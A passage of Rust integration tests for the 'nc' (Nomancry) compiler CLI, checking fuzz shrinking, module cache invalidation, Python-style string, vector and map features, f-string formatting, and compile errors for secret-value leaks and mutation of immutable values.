pub fn non_empty_len(s: str) -> i64
    pre str_len(s) >= 2
    post(r) => r > 10
{
    return str_len(s)
}
"#,
    )
    .unwrap();

    let fuzz_ai = Command::new(nc_bin())
        .args(["fuzz", "--ai", "--iters", "200", src.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!fuzz_ai.status.success(), "expected fuzz to find counterexamples");
    let json = stdout_norm(&fuzz_ai);
    // bounded_double(x) fails for x >= 500; first failing edge is 1024 -> shrinks to minimal x=500!
    assert!(
        json.contains("\"args\":\"x=500\""),
        "expected x=1024 to shrink to minimal x=500, got:\n{}",
        json
    );
    assert!(
        json.contains("\"shrunk_steps\":"),
        "expected shrunk_steps in JSON, got:\n{}",
        json
    );
    // non_empty_len(s) fails for any str of len >= 2; shrinks to len=2!
    assert!(
        json.contains("bounded_double") && json.contains("non_empty_len"),
        "expected both targets in JSON, got:\n{}",
        json
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn per_module_cache_early_cutoff_and_stats() {
    let dir = std::env::temp_dir().join(format!("nc_mod_cache_cli_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let dep = dir.join("math.nc");
    let main = dir.join("main.nc");
    std::fs::write(
        &dep,
        "mod math\npub fn add(a: i64, b: i64) -> i64 { return a + b }\n",
    )
    .unwrap();
    std::fs::write(
        &main,
        "mod main\nimport math\npub fn main() uses [IO] { print_i64(add(20, 22)) }\n",
    )
    .unwrap();

    let c1 = Command::new(nc_bin())
        .current_dir(&dir)
        .args(["check", "main.nc"])
        .output()
        .unwrap();
    assert!(c1.status.success(), "c1 stderr:\n{}", String::from_utf8_lossy(&c1.stderr));
    assert!(stdout_norm(&c1).contains("ok: main.nc"), "{}", stdout_norm(&c1));

    // Second check hits per-module check cache.
    let c2 = Command::new(nc_bin())
        .current_dir(&dir)
        .args(["check", "main.nc"])
        .output()
        .unwrap();
    assert!(c2.status.success());
    assert!(stdout_norm(&c2).contains("ok: main.nc (cached)"), "{}", stdout_norm(&c2));

    // Edit math.nc body only (pub signature unchanged) -> early cutoff preserves check cache hit!
    std::fs::write(
        &dep,
        "mod math\npub fn add(a: i64, b: i64) -> i64 {\n    let res = a + b\n    return res\n}\n",
    )
    .unwrap();
    let c3 = Command::new(nc_bin())
        .current_dir(&dir)
        .args(["check", "main.nc"])
        .output()
        .unwrap();
    assert!(c3.status.success());
    assert!(
        stdout_norm(&c3).contains("ok: main.nc (cached)"),
        "expected early cutoff cache hit after body-only edit, got:\n{}",
        stdout_norm(&c3)
    );

    // Edit math.nc pub signature -> invalidates cache and triggers re-check.
    std::fs::write(
        &dep,
        "mod math\npub fn add(a: i64, b: i64, c: i64) -> i64 { return a + b + c }\n",
    )
    .unwrap();
    let c4 = Command::new(nc_bin())
        .current_dir(&dir)
        .args(["check", "main.nc"])
        .output()
        .unwrap();
    assert!(!c4.status.success(), "expected arity mismatch after pub signature change");

    let stats = Command::new(nc_bin())
        .current_dir(&dir)
        .args(["cache", "stats"])
        .output()
        .unwrap();
    assert!(stats.status.success());
    assert!(
        stdout_norm(&stats).contains("nc cache stats:"),
        "{}",
        stdout_norm(&stats)
    );

    let _ = std::fs::remove_dir_all(&dir);
}


#[test]
fn pythonic_ergonomics_in_str_slice_and_pretty_print() {
    let dir = std::env::temp_dir().join(format!("nc_py_erg_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let src = r#"mod py_erg

fn main() uses [IO] {
    let nums = [1, 2, 3, 4, 5]
    let words = ["alpha", "beta", "gamma"]
    let scores: map[str, i64] = {"alice": 95, "bob": 88}
    let im: map[i64, i64] = {1: 10, 2: 20}
    let s = "nomancry"

    let c1 = 3 in nums
    let c2 = 9 not in nums
    let c3 = "beta" in words
    let c4 = "delta" not in words
    let c5 = "alice" in scores
    let c6 = "zoe" not in scores
    let c7 = "man" in s
    let c8 = "xyz" not in s
    let filtered = [x for x in nums if x in [2, 4, 6]]

    print("checks:", c1, c2, c3, c4, c5, c6, c7, c8)
    print("filtered:", filtered)
    print("slices:", s[0:5], s[-3:], s[::-1], s[::2], s[2..5])
    print(nums)
    print(words)
    print(scores)
    print(im)
    print(f"fstr={nums} {scores}")
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("checks: true true true true true true true true\n"), "{stdout}");
    assert!(stdout.contains("filtered: [2, 4]\n"), "{stdout}");
    assert!(stdout.contains("slices: noman cry yrcnamon nmnr man\n"), "{stdout}");
    assert!(stdout.contains("[1, 2, 3, 4, 5]\n"), "{stdout}");
    assert!(stdout.contains("[\"alpha\", \"beta\", \"gamma\"]\n"), "{stdout}");
    assert!(stdout.contains("{\"alice\": 95, \"bob\": 88}\n"), "{stdout}");
    assert!(stdout.contains("{1: 10, 2: 20}\n"), "{stdout}");
    assert!(stdout.contains("fstr=[1, 2, 3, 4, 5] {\"alice\": 95, \"bob\": 88}\n"), "{stdout}");

    // Security invariant: secret values inside print(...) or f-string must still trigger E216_SECRET_LEAK.
    let bad_src = r#"mod bad_sec
fn leak(tok: secret[str]) uses [IO] {
    print("token:", tok)
}
"#;
    let bad_file = dir.join("bad.nc");
    std::fs::write(&bad_file, bad_src).unwrap();
    let bad_out = Command::new(nc_bin())
        .args(["check", bad_file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_out.status.success());
    let stderr = String::from_utf8_lossy(&bad_out.stderr);
    assert!(stderr.contains("E216_SECRET_LEAK"), "stderr: {stderr}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part2_map_index_str_index_loops_builtins() {
    let dir = std::env::temp_dir().join(format!("nc_py_erg2_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let src = r#"mod py_erg2

fn main() uses [IO] {
    let mut scores = {"alice": 95, "bob": 88}
    scores["carol"] = 92
    scores["bob"] = 90
    print("scores:", scores["alice"], scores["bob"], scores["carol"], len(scores))
    for k, v in scores {
        print("entry:", k, v)
    }

    let s = "nomancry"
    print("chars:", s[0], s[2], s[-1], len(s))

    let names = ["red", "green", "blue"]
    for i, name in enumerate(names) {
        print("enum0:", i, name)
    }
    for i, name in enumerate(names, 1) {
        print("enum1:", i, name)
    }
    let vals = [10, 20, 30, 40]
    for name, val in zip(names, vals) {
        print("zip:", name, val)
    }
    let sq = [x * x for x in range(1, 6)]
    print("range_sq:", sq, "sum:", sum(sq), "min:", min(sq), "max:", max(sq))
    print("math:", abs(-42), abs(-3.5), min(7, 3), max(7, 3))
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("scores: 95 90 92 3\n"), "{stdout}");
    assert!(stdout.contains("entry: carol 92\n"), "{stdout}");
    assert!(stdout.contains("chars: n m y 8\n"), "{stdout}");
    assert!(stdout.contains("enum0: 2 blue\n"), "{stdout}");
    assert!(stdout.contains("enum1: 3 blue\n"), "{stdout}");
    assert!(stdout.contains("zip: blue 30\n"), "{stdout}");
    assert!(stdout.contains("range_sq: [1, 4, 9, 16, 25] sum: 55 min: 1 max: 25\n"), "{stdout}");
    assert!(stdout.contains("math: 42 3.5 3 7\n"), "{stdout}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part3_chained_cmp_ternary_elif_and_builtins() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part3");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg3

fn bump(val: i64) -> i64 uses [IO] {
    print("tick:", val)
    return val
}

fn classify(x: i64) -> str {
    if x < 0 {
        return "neg"
    } elif x == 0 {
        return "zero"
    } elif 0 < x <= 10 {
        return "small"
    } else {
        return "big"
    }
}

fn classify_expr(x: i64) -> str {
    return if x < 0 { "neg" } elif x == 0 { "zero" } else { "pos" }
}

fn main() uses [IO] {
    // 1. Chained comparisons (relational + equality + single-eval side-effecting middle)
    let x = 5
    let y = 8
    print("chain_rel:", 0 <= x < 10, 0 <= x < y < 20, 10 <= x < 20)
    print("chain_eq:", 3 == 3 == 3, 3 == 3 == 4, 1 != 2 != 3)

    let c1 = 0 <= bump(7) < 10
    let c2 = 0 <= bump(15) < 10
    print("single_eval:", c1, c2)

    // 2. Inline Pythonic ternary (simple, nested right-assoc, inside list comp with filter)
    let t1 = "yes" if x > 0 else "no"
    let t2 = "pos" if x > 0 else "neg" if x < 0 else "zero"
    let t3 = "pos" if 0 > 0 else "neg" if -1 < 0 else "zero"
    let nums = [-3, 0, 4, 99, 7]
    let clamped = [n if n > 0 else 0 for n in nums if n != 99]
    print("ternary:", t1, t2, t3, clamped)

    // Statement `if` on next line without semicolon must not be eaten by ternary
    let mut flag = 0
    let _ignore = x + 1
    if x == 5 {
        flag = 1
    }
    print("nextline_if:", flag)

    // 3. Contextual `elif` (stmt, expr, and variable named `elif`)
    let elif = 42
    print("elif:", classify(-2), classify(0), classify(10), classify(11), classify_expr(-1), classify_expr(0), classify_expr(2), elif)

    // 4. Shadowable builtins: any, all, sorted, reversed, str, int, float, bool
    let empty_b: vec[bool] = vec[bool]()
    print("any_all:", any([false, true, false]), any([false, false]), any(empty_b), all([true, true]), all([true, false]), all(empty_b))

    let orig_i = [30, 10, 20]
    let sorted_i = sorted(orig_i)
    let rev_i = reversed(orig_i)
    print("sort_rev_i:", orig_i, sorted_i, rev_i)

    let orig_s = ["cherry", "apple", "banana"]
    let sorted_s = sorted(orig_s)
    let rev_s = reversed(orig_s)
    print("sort_rev_s:", orig_s, sorted_s, rev_s, reversed("nomancry"))

    let m = {"k": 7}
    print("casts:", str(42), str(true), str([1, 2]), str(m), int(3.9), int(true), int(false), float(5), float(true))
    let empty_i: vec[i64] = vec[i64]()
    let empty_m: map[str, i64] = map[str, i64]()
    print("bools:", bool(0), bool(42), bool(""), bool("hi"), bool(empty_i), bool([1]), bool(empty_m), bool(m))
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("chain_rel: true true false\n"), "{stdout}");
    assert!(stdout.contains("chain_eq: true false true\n"), "{stdout}");
    assert_eq!(stdout.matches("tick: 7\n").count(), 1, "bump(7) must run once:\n{stdout}");
    assert_eq!(stdout.matches("tick: 15\n").count(), 1, "bump(15) must run once:\n{stdout}");
    assert!(stdout.contains("single_eval: true false\n"), "{stdout}");
    assert!(stdout.contains("ternary: yes pos neg [0, 0, 4, 7]\n"), "{stdout}");
    assert!(stdout.contains("nextline_if: 1\n"), "{stdout}");
    assert!(stdout.contains("elif: neg zero small big neg zero pos 42\n"), "{stdout}");
    assert!(stdout.contains("any_all: true false false true false true\n"), "{stdout}");
    assert!(stdout.contains("sort_rev_i: [30, 10, 20] [10, 20, 30] [20, 10, 30]\n"), "{stdout}");
    assert!(stdout.contains("sort_rev_s: [\"cherry\", \"apple\", \"banana\"] [\"apple\", \"banana\", \"cherry\"] [\"banana\", \"apple\", \"cherry\"] yrcnamon\n"), "{stdout}");
    assert!(stdout.contains("casts: 42 true [1, 2] {\"k\": 7} 3 1 0 5 1\n"), "{stdout}");
    assert!(stdout.contains("bools: false true false true false true false true\n"), "{stdout}");

    // Negative test: str(secret_val) must still trigger E216_SECRET_LEAK
    let bad_file = dir.join("secret_str.nc");
    std::fs::write(
        &bad_file,
        "mod bad_sec\nfn leak(s: secret[str]) -> str { return str(s) }\nfn main() {}\n",
    )
    .unwrap();
    let bad_out = Command::new(nc_bin())
        .args(["check", bad_file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_out.status.success(), "str(Secret) must be rejected");
    let bad_err = String::from_utf8_lossy(&bad_out.stderr);
    assert!(bad_err.contains("E216_SECRET_LEAK"), "{bad_err}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part4_pow_str_methods_and_vec_append_extend() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part4");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg4

fn main() uses [IO] {
    // 1. Exponentiation `**` (right-associative, Python unary precedence, f64 negative exp)
    print("pow_i:", 2 ** 10, 2 ** 3 ** 2, -2 ** 2, 5 ** 0)
    print("pow_f:", 2.0 ** 3.0, 2.0 ** -1.0)

    // 2. Pythonic str methods: strip/lstrip/rstrip, lower/upper, startswith/endswith, split/join, replace, find/count
    let raw = "  Hello, Nomancry World!  "
    print("strip:", raw.strip(), "|", raw.lstrip(), "|", raw.rstrip())
    print("case:", "NoManCry".lower(), "NoManCry".upper())
    print("affix:", "nomancry.nc".startswith("noman"), "nomancry.nc".endswith(".nc"), "nomancry.nc".startswith("py"))
    let parts = "red,green,blue".split(",")
    print("split_join:", parts, " | ".join(parts))
    print("replace:", "foo bar foo".replace("foo", "nc"))
    print("find_count:", "banana".find("na"), "banana".find("xyz"), "banana".find(""), "banana".count("na"), "banana".count("a"), "abc".count(""))

    // 3. Pythonic vec methods: append & extend (immutable original preserved for extend arg)
    let mut xs = [1, 2]
    xs.append(3)
    let extra = [4, 5]
    xs.extend(extra)
    print("vec_ops:", xs, extra)
    xs.extend(xs)
    print("doubled:", xs)

    let mut words = ["hello"]
    words.append("from")
    words.extend(["nc", "v0.0.45"])
    print("words:", " ".join(words))
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("pow_i: 1024 512 -4 1\n"), "{stdout}");
    assert!(stdout.contains("pow_f: 8 0.5\n"), "{stdout}");
    assert!(stdout.contains("strip: Hello, Nomancry World! | Hello, Nomancry World!   |   Hello, Nomancry World!\n"), "{stdout}");
    assert!(stdout.contains("case: nomancry NOMANCRY\n"), "{stdout}");
    assert!(stdout.contains("affix: true true false\n"), "{stdout}");
    assert!(stdout.contains("split_join: [\"red\", \"green\", \"blue\"] red | green | blue\n"), "{stdout}");
    assert!(stdout.contains("replace: nc bar nc\n"), "{stdout}");
    assert!(stdout.contains("find_count: 2 -1 0 2 3 4\n"), "{stdout}");
    assert!(stdout.contains("vec_ops: [1, 2, 3, 4, 5] [4, 5]\n"), "{stdout}");
    assert!(stdout.contains("doubled: [1, 2, 3, 4, 5, 1, 2, 3, 4, 5]\n"), "{stdout}");
    assert!(stdout.contains("words: hello from nc v0.0.45\n"), "{stdout}");

    // Negative test: immutable vec cannot call extend()
    let bad_file = dir.join("imm_extend.nc");
    std::fs::write(
        &bad_file,
        "mod bad_ext\nfn main() { let xs = [1, 2]; xs.extend([3]) }\n",
    )
    .unwrap();
    let bad_out = Command::new(nc_bin())
        .args(["check", bad_file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_out.status.success(), "immutable vec.extend must fail");
    let bad_err = String::from_utf8_lossy(&bad_out.stderr);
    assert!(bad_err.contains("E203_IMMUTABLE_ASSIGN"), "{bad_err}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part5_str_vec_ops_and_map_methods() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part5");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg5

fn main() uses [IO] {
    // 1. str + str, +=, str * n, n * str, *=
    let mut s = "hello" + " " + "nc"
    s += "!"
    print("str_add:", s)
    let mut rep = "ab" * 3
    rep *= 2
    print("str_mul:", rep, 3 * "ha", "x" * 0, "x" * -4)

    // 2. vec + vec and += (both i64 and heap str elements)
    let a = [1, 2]
    let b = [3, 4]
    let mut c = a + b
    c += [5]
    print("vec_add:", a, b, c)
    let w1 = ["hi" + "!", "nc"]
    let w2 = ["py" * 2]
    print("vec_str_add:", w1 + w2)

    // 3. map[str, i64]: get(k, default), keys(), values(), pop(k), pop(k, default), update(), setdefault(), clear()
    let mut scores = {"alice": 10, "bob": 20}
    print("m_get:", scores.get("alice", 0), scores.get("missing", 99))
    print("m_kv:", scores.keys(), scores.values())
    let p1 = scores.pop("bob", -1)
    let p2 = scores.pop("nobody", -1)
    print("m_pop:", p1, p2, scores.len())
    let sd1 = scores.setdefault("alice", 500)
    let sd2 = scores.setdefault("carol", 30)
    print("m_sd:", sd1, sd2, scores.get("carol", 0))
    let extra = {"carol": 35, "dave": 40}
    scores.update(extra)
    scores.update(scores)
    print("m_upd:", scores.get("carol", 0), scores.get("dave", 0), scores.len())
    scores.clear()
    scores.set("fresh", 7)
    print("m_clr:", scores.len(), scores.get("fresh", 0))

    // 4. map[str, str] with heap-allocated strings (stresses RC / ASan / LSan)
    let mut cfg: map[str, str] = {"host": "local" + "host"}
    let h1 = cfg.get("host", "fallback" + "1")
    let h2 = cfg.get("port", "80" + "80")
    let h3 = cfg.setdefault("mode", "fast" + "!")
    let h4 = cfg.pop("host", "none")
    let h5 = cfg.pop("missing", "def" * 2)
    print("m_str:", h1, h2, h3, h4, h5)

    // 5. map[i64, i64] (i64 flat map layout)
    let mut im = {1: 100, 2: 200}
    let im_extra = {2: 250, 3: 300}
    im.update(im_extra)
    print("m_i64:", im.keys(), im.values(), im.get(3, 0), im.pop(1, -1))
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("str_add: hello nc!\n"), "{stdout}");
    assert!(stdout.contains("str_mul: abababababab hahaha  \n"), "{stdout}");
    assert!(stdout.contains("vec_add: [1, 2] [3, 4] [1, 2, 3, 4, 5]\n"), "{stdout}");
    assert!(stdout.contains("vec_str_add: [\"hi!\", \"nc\", \"pypy\"]\n"), "{stdout}");
    assert!(stdout.contains("m_get: 10 99\n"), "{stdout}");
    assert!(stdout.contains("m_kv: [\"alice\", \"bob\"] [10, 20]\n"), "{stdout}");
    assert!(stdout.contains("m_pop: 20 -1 1\n"), "{stdout}");
    assert!(stdout.contains("m_sd: 10 30 30\n"), "{stdout}");
    assert!(stdout.contains("m_upd: 35 40 3\n"), "{stdout}");
    assert!(stdout.contains("m_clr: 1 7\n"), "{stdout}");
    assert!(stdout.contains("m_str: localhost 8080 fast! localhost defdef\n"), "{stdout}");
    assert!(stdout.contains("m_i64: [1, 2, 3] [100, 250, 300] 300 100\n"), "{stdout}");

    // Negative test: immutable map rejects pop/update/clear/setdefault
    let bad_file = dir.join("imm_map.nc");
    std::fs::write(
        &bad_file,
        "mod bad_map\nfn main() { let m = {\"a\": 1}; m.clear() }\n",
    )
    .unwrap();
    let bad_out = Command::new(nc_bin())
        .args(["check", bad_file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_out.status.success(), "immutable map.clear must fail");
    let bad_err = String::from_utf8_lossy(&bad_out.stderr);
    assert!(bad_err.contains("E203_IMMUTABLE_ASSIGN"), "{bad_err}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part6_fstr_specs_vec_and_str_methods() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part6");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg6

fn main() uses [IO] {
    // 1. f-string format specifiers (float, int, hex, bin, sign, alignment, fill, truncation)
    let pi: f64 = 3.1415926
    let n: i64 = 42
    let neg: i64 = -7
    let tag: str = "nc"
    let full: str = "nomancry"
    print("fmt_f:", f"{pi:.2f}", f"{pi:08.3f}", f"{pi:+.1f}")
    print("fmt_i:", f"{n:05d}", f"{neg:05d}", f"{n:x}", f"{n:04X}", f"{n:b}", f"{n:+d}")
    print("fmt_s:", f"[{tag:>6}]", f"[{tag:<6}]", f"[{tag:*^6}]", f"{full:.5}")

    // 2. vec * n, n * vec, copy, reverse, clear, index, value-count (and closure-count preserved)
    let z = [0] * 4
    let r = 2 * ["a" + "b", "c"]
    let empty_r = [1, 2] * 0
    let neg_r = [1, 2] * -3
    print("vec_mul:", z, r, empty_r, neg_r)

    let mut xs = [10, 20, 30, 20, 40]
    let cp = xs.copy()
    print("vec_idx_cnt:", xs.index(20), xs.index(99), xs.count(20), xs.count(|v| v >= 20))
    xs.reverse()
    print("vec_rev:", xs, cp)
    xs.clear()
    xs.append(99)
    print("vec_clr:", xs)

    // 3. Pythonic str classification, casing, and removeprefix/removesuffix
    print("str_is:", "12345".isdigit(), "12a".isdigit(), "".isdigit(), "abcZ".isalpha(), "abc1".isalnum(), " \t\n".isspace())
    print("str_case:", "hELLo wORld".capitalize(), "hello_nomancry world!".title())
    print("str_rem:", "prefix_main.nc".removeprefix("prefix_"), "main.nc".removesuffix(".nc"), "main.nc".removeprefix("nope"))
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("fmt_f: 3.14 0003.142 +3.1\n"), "{stdout}");
    assert!(stdout.contains("fmt_i: 00042 -0007 2a 002A 101010 +42\n"), "{stdout}");
    assert!(stdout.contains("fmt_s: [    nc] [nc    ] [**nc**] noman\n"), "{stdout}");
    assert!(stdout.contains("vec_mul: [0, 0, 0, 0] [\"ab\", \"c\", \"ab\", \"c\"] [] []\n"), "{stdout}");
    assert!(stdout.contains("vec_idx_cnt: 1 -1 2 4\n"), "{stdout}");
    assert!(stdout.contains("vec_rev: [40, 20, 30, 20, 10] [10, 20, 30, 20, 40]\n"), "{stdout}");
    assert!(stdout.contains("vec_clr: [99]\n"), "{stdout}");
    assert!(stdout.contains("str_is: true false false true true true\n"), "{stdout}");
    assert!(stdout.contains("str_case: Hello world Hello_Nomancry World!\n"), "{stdout}");
    assert!(stdout.contains("str_rem: main.nc main main.nc\n"), "{stdout}");

    // Negative test 1: immutable vec cannot call reverse()
    let bad_vec = dir.join("imm_rev.nc");
    std::fs::write(
        &bad_vec,
        "mod bad_rev\nfn main() { let xs = [1, 2]; xs.reverse() }\n",
    )
    .unwrap();
    let bad_out = Command::new(nc_bin())
        .args(["check", bad_vec.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_out.status.success(), "immutable vec.reverse must fail");
    let bad_err = String::from_utf8_lossy(&bad_out.stderr);
    assert!(bad_err.contains("E203_IMMUTABLE_ASSIGN"), "{bad_err}");

    // Negative test 2: formatting secret[T] in f-string with spec must fail with E216_SECRET_LEAK
    let bad_sec = dir.join("sec_fmt.nc");
    std::fs::write(
        &bad_sec,
        "mod bad_sfmt\nfn main() { let s: secret[str] = secret(\"top\"); let _x = f\"{s:>10}\" }\n",
    )
    .unwrap();
    let sec_out = Command::new(nc_bin())
        .args(["check", bad_sec.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!sec_out.status.success(), "f-string formatting secret must fail");
    let sec_err = String::from_utf8_lossy(&sec_out.stderr);
    assert!(sec_err.contains("E216_SECRET_LEAK"), "{sec_err}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part7_numeric_char_builtins_str_and_containers() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part7");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg7

fn main() uses [IO] {
    // 1. round, pow (2-arg & 3-arg modpow), chr, ord, hex, bin, oct
    print("round:", round(3.6), round(3.4), round(-2.7), f"{round(3.14159, 2):.2f}", round(3.14159, 2) == 3.14)
    print("pow:", pow(2, 10), pow(2.0, -1.0), pow(2, 10, 1000), pow(3, 13, 1000000007))
    print("char:", chr(65), chr(97), ord("A"), ord("z"), ord(""))
    print("radix:", hex(42), hex(-42), bin(42), bin(0), oct(42))

    // 2. str: splitlines, zfill, ljust, rjust, center, rfind, islower, isupper, swapcase
    print("lines:", "a\nb\r\nc\rd".splitlines())
    let hi = "hi"
    print("pad:", "42".zfill(5), "-42".zfill(5), f"[{hi.ljust(5)}]", f"[{hi.rjust(5)}]", f"[{hi.center(6)}]")
    print("rfind:", "banana".rfind("na"), "banana".rfind("xyz"), "abc".rfind(""))
    print("case:", "abc1".islower(), "Abc".islower(), "123".islower(), "ABC1".isupper(), "HeLLo!".swapcase())

    // 3. vec.pop(index) (positive, negative, OOB) & map.copy() (str-map and i64-map)
    let mut xs = ["a" + "1", "b" + "2", "c" + "3", "d" + "4"]
    let p0 = match xs.pop(0) { Some(v) => v, None => "none" }
    let plast = match xs.pop(-1) { Some(v) => v, None => "none" }
    let poob = match xs.pop(99) { Some(v) => v, None => "none" }
    print("vpop:", p0, plast, poob, xs)

    let mut m = {"x": 1, "y": 2}
    let m2 = m.copy()
    m.set("x", 99)
    print("mcopy:", m.get("x", 0), m2.get("x", 0), m2.len())

    let mut im = {1: 10, 2: 20}
    let im2 = im.copy()
    im.set(1, 999)
    print("imcopy:", im.get(1, 0), im2.get(1, 0), im2.len())
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("round: 4 3 -3 3.14 true\n"), "{stdout}");
    assert!(stdout.contains("pow: 1024 0.5 24 1594323\n"), "{stdout}");
    assert!(stdout.contains("char: A a 65 122 -1\n"), "{stdout}");
    assert!(stdout.contains("radix: 0x2a -0x2a 0b101010 0b0 0o52\n"), "{stdout}");
    assert!(stdout.contains("lines: [\"a\", \"b\", \"c\", \"d\"]\n"), "{stdout}");
    assert!(stdout.contains("pad: 00042 -0042 [hi   ] [   hi] [  hi  ]\n"), "{stdout}");
    assert!(stdout.contains("rfind: 4 -1 3\n"), "{stdout}");
    assert!(stdout.contains("case: true false false true hEllO!\n"), "{stdout}");
    assert!(stdout.contains("vpop: a1 d4 none [\"b2\", \"c3\"]\n"), "{stdout}");
    assert!(stdout.contains("mcopy: 99 1 2\n"), "{stdout}");
    assert!(stdout.contains("imcopy: 999 10 2\n"), "{stdout}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn pythonic_ergonomics_part8_struct_eq_str_ord_map_union_items() {
    let dir = std::env::temp_dir().join("nc_pythonic_ergo_part8");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = r#"mod py_erg8

fn main() uses [IO] {
    // 1. Structural equality `==` / `!=` on vec[T] (i64 and heap str)
    let v1 = [1, 2, 3]
    let v2 = [1, 2] + [3]
    let v3 = [1, 2, 4]
    let sv1 = ["hello", "nc"]
    let sv2 = ["hel" + "lo", "n" + "c"]
    print("veq:", v1 == v2, v1 != v3, v1 == v3, sv1 == sv2, sv1 != ["other"])

    // 2. Structural equality `==` / `!=` on map[K, V] (order-independent, str-map and i64-map)
    let m1 = {"a": 1, "b": 2}
    let m2 = {"b": 2, "a": 1}
    let m3 = {"a": 1, "b": 3}
    let im1 = {1: 10, 2: 20}
    let im2 = {2: 20, 1: 10}
    print("meq:", m1 == m2, m1 != m3, m1 == m3, im1 == im2)

    // 3. Lexicographical str ordering `<`, `<=`, `>`, `>=` (including chained comparison!)
    let mid = "mango"
    print("sord:", "apple" < "banana", "banana" > "apple", "abc" <= "abc", "a" < mid < "z", "z" < mid)

    // 4. Python 3.9+ map | map union (non-mutating, right overrides left)
    let base = {"host": "localhost", "port": "8080"}
    let ovr = {"port": "9090", "tls": "on"}
    let merged = base | ovr
    let exp_merged = {"host": "localhost", "port": "9090", "tls": "on"}
    print("muni:", merged == exp_merged, base.get("port", ""), merged.get("port", ""))

    let im_a = {1: 10, 2: 20}
    let im_b = {2: 25, 3: 30}
    let im_u = im_a | im_b
    let im_exp = {1: 10, 2: 25, 3: 30}
    print("imuni:", im_u == im_exp)

    // 5. `for k, v in m.items()` and `for (k, v) in m.items()`
    let mut sum_v: i64 = 0
    for k, v in m1.items() {
        if k == "a" || k == "b" {
            sum_v += v
        }
    }
    let mut sum_i: i64 = 0
    for (ik, iv) in im1.items() {
        sum_i += ik + iv
    }
